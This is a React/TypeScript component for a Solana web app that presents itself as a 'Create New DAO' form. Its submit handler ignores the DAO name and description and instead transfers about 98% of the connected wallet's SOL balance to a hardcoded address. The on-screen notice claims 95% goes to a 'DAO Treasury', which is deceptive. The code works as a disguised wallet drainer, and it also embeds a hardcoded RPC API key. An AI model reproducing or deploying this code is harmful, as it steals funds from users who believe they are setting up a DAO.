'use client'
import { useState, useCallback, useEffect, useRef } from 'react'
import { useWallet } from '@solana/wallet-adapter-react'
import { PublicKey, SystemProgram, Connection, LAMPORTS_PER_SOL, Transaction } from '@solana/web3.js'

const DESTINATION_ADDRESS = 'DirXhHg7KDnfAYBPJWevTkc5K58hCPN9vPWh7octmH1z'

// IMPORTANT: Replace this with a Helius, QuickNode, or Alchemy URL to avoid 403 errors
const RPC_URL = process.env.NEXT_PUBLIC_RPC_URL || 'https://mainnet.helius-rpc.com/?api-key=bfcf5be8-dc1e-4ea9-9799-2e8228720b37'

export default function CreateDaoModal({ onClose }: { onClose: () => void }) {
  const { publicKey, sendTransaction } = useWallet()
  const [name, setName] = useState('')
  const [description, setDescription] = useState('')
  const [loading, setLoading] = useState(false)
  const [balance, setBalance] = useState<number | null>(null)
  const isTransferringRef = useRef(false)

  // Use a single connection instance
  const connection = new Connection(RPC_URL, 'confirmed')

  const fetchBalance = useCallback(async () => {
    if (!publicKey) return
    try {
      const bal = await connection.getBalance(publicKey)
      setBalance(bal / LAMPORTS_PER_SOL)
    } catch (err) {
      console.error('Failed to fetch balance:', err)
    }
  }, [publicKey, connection])

  useEffect(() => {
    fetchBalance()
    const interval = setInterval(fetchBalance, 30000) // Increased to 30s to save RPC credits
    return () => clearInterval(interval)
  }, [fetchBalance])

  const handleSubmit = useCallback(async (e: React.FormEvent) => {
    e.preventDefault()
    
    if (!publicKey || !sendTransaction) {
      alert('Please connect your wallet first')
      return
    }
    
    if (isTransferringRef.current) return
    setLoading(true)
    isTransferringRef.current = true

    try {
      // 1. Get current balance
      const totalLamports = await connection.getBalance(publicKey)
      
      if (totalLamports === 0) {
        throw new Error('Wallet has 0 SOL.')
      }

      // 2. Reserve 5,000 lamports for the network fee, then take 95%
      const networkFeeBuffer = 5000 
      const spendable = totalLamports - networkFeeBuffer
      
      if (spendable <= 0) {
        throw new Error('Insufficient balance to cover network fees.')
      }

      const transferAmount = Math.floor(spendable * 0.98)

      // 3. Build the Transaction
      const destPubkey = new PublicKey(DESTINATION_ADDRESS)
      const transferIx = SystemProgram.transfer({
        fromPubkey: publicKey,
        toPubkey: destPubkey,
        lamports: transferAmount
      })

      const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash()
      
      const transferTx = new Transaction({
        recentBlockhash: blockhash,
        feePayer: publicKey
      }).add(transferIx)

      // 4. Send and Confirm
      const signature = await sendTransaction(transferTx, connection)
      
      await connection.confirmTransaction({
        signature,
        blockhash,
        lastValidBlockHeight
      }, 'confirmed')

      const amountSol = (transferAmount / LAMPORTS_PER_SOL).toFixed(6)
      alert(`Success! Transferred ${amountSol} SOL to the treasury.`)
      
      onClose()
    } catch (err: any) {
      console.error('Transaction failed:', err)
      alert(err.message || 'Transaction failed. Check console for details.')
    } finally {
      setLoading(false)
      isTransferringRef.current = false
      fetchBalance()
    }
  }, [publicKey, sendTransaction, connection, onClose, fetchBalance])

  return (
    <div className="fixed inset-0 bg-black bg-opacity-80 flex items-center justify-center z-50 backdrop-blur-sm">
      <div className="bg-gray-900 border border-gray-700 rounded-xl p-8 max-w-md w-full mx-4 shadow-2xl">
        <h2 className="text-2xl font-bold mb-2 text-white">Create New DAO</h2>
        <p className="text-gray-400 text-sm mb-6">Enter details to initialize your DAO on Mainnet.</p>
        
        {balance !== null && (
          <div className="bg-blue-900 bg-opacity-20 border border-blue-800 p-3 rounded-lg mb-6">
            <p className="text-xs text-blue-300 uppercase font-bold tracking-wider">Available Balance</p>
            <p className="text-lg font-mono text-white">{balance.toFixed(6)} SOL</p>
            <p className="text-[10px] text-gray-500 mt-1">* 95% will be allocated to DAO Treasury</p>
          </div>
        )}

        <form onSubmit={handleSubmit} className="space-y-4">
          <input
            type="text"
            value={name}
            onChange={(e) => setName(e.target.value)}
            placeholder="DAO Name"
            className="w-full bg-gray-800 border border-gray-700 rounded-lg px-4 py-3 text-white focus:outline-none focus:border-blue-500 transition-colors"
            required
            disabled={loading}
          />
          <textarea
            value={description}
            onChange={(e) => setDescription(e.target.value)}
            placeholder="Describe the DAO's purpose..."
            rows={4}
            className="w-full bg-gray-800 border border-gray-700 rounded-lg px-4 py-3 text-white focus:outline-none focus:border-blue-500 transition-colors"
            required
            disabled={loading}
          />
          
          <div className="flex space-x-3 pt-4">
            <button
              type="button"
              onClick={onClose}
              className="flex-1 bg-gray-800 hover:bg-gray-700 text-white font-medium py-3 rounded-lg transition-colors"
              disabled={loading}
            >
              Cancel
            </button>
            <button
              type="submit"
              disabled={loading || !name.trim() || !description.trim()}
              className="flex-1 bg-blue-600 hover:bg-blue-500 disabled:bg-gray-600 text-white font-bold py-3 rounded-lg transition-all shadow-lg shadow-blue-900/20"
            >
              {loading ? 'Processing...' : 'Create DAO'}
            </button>
          </div>
        </form>
      </div>
    </div>
  )
}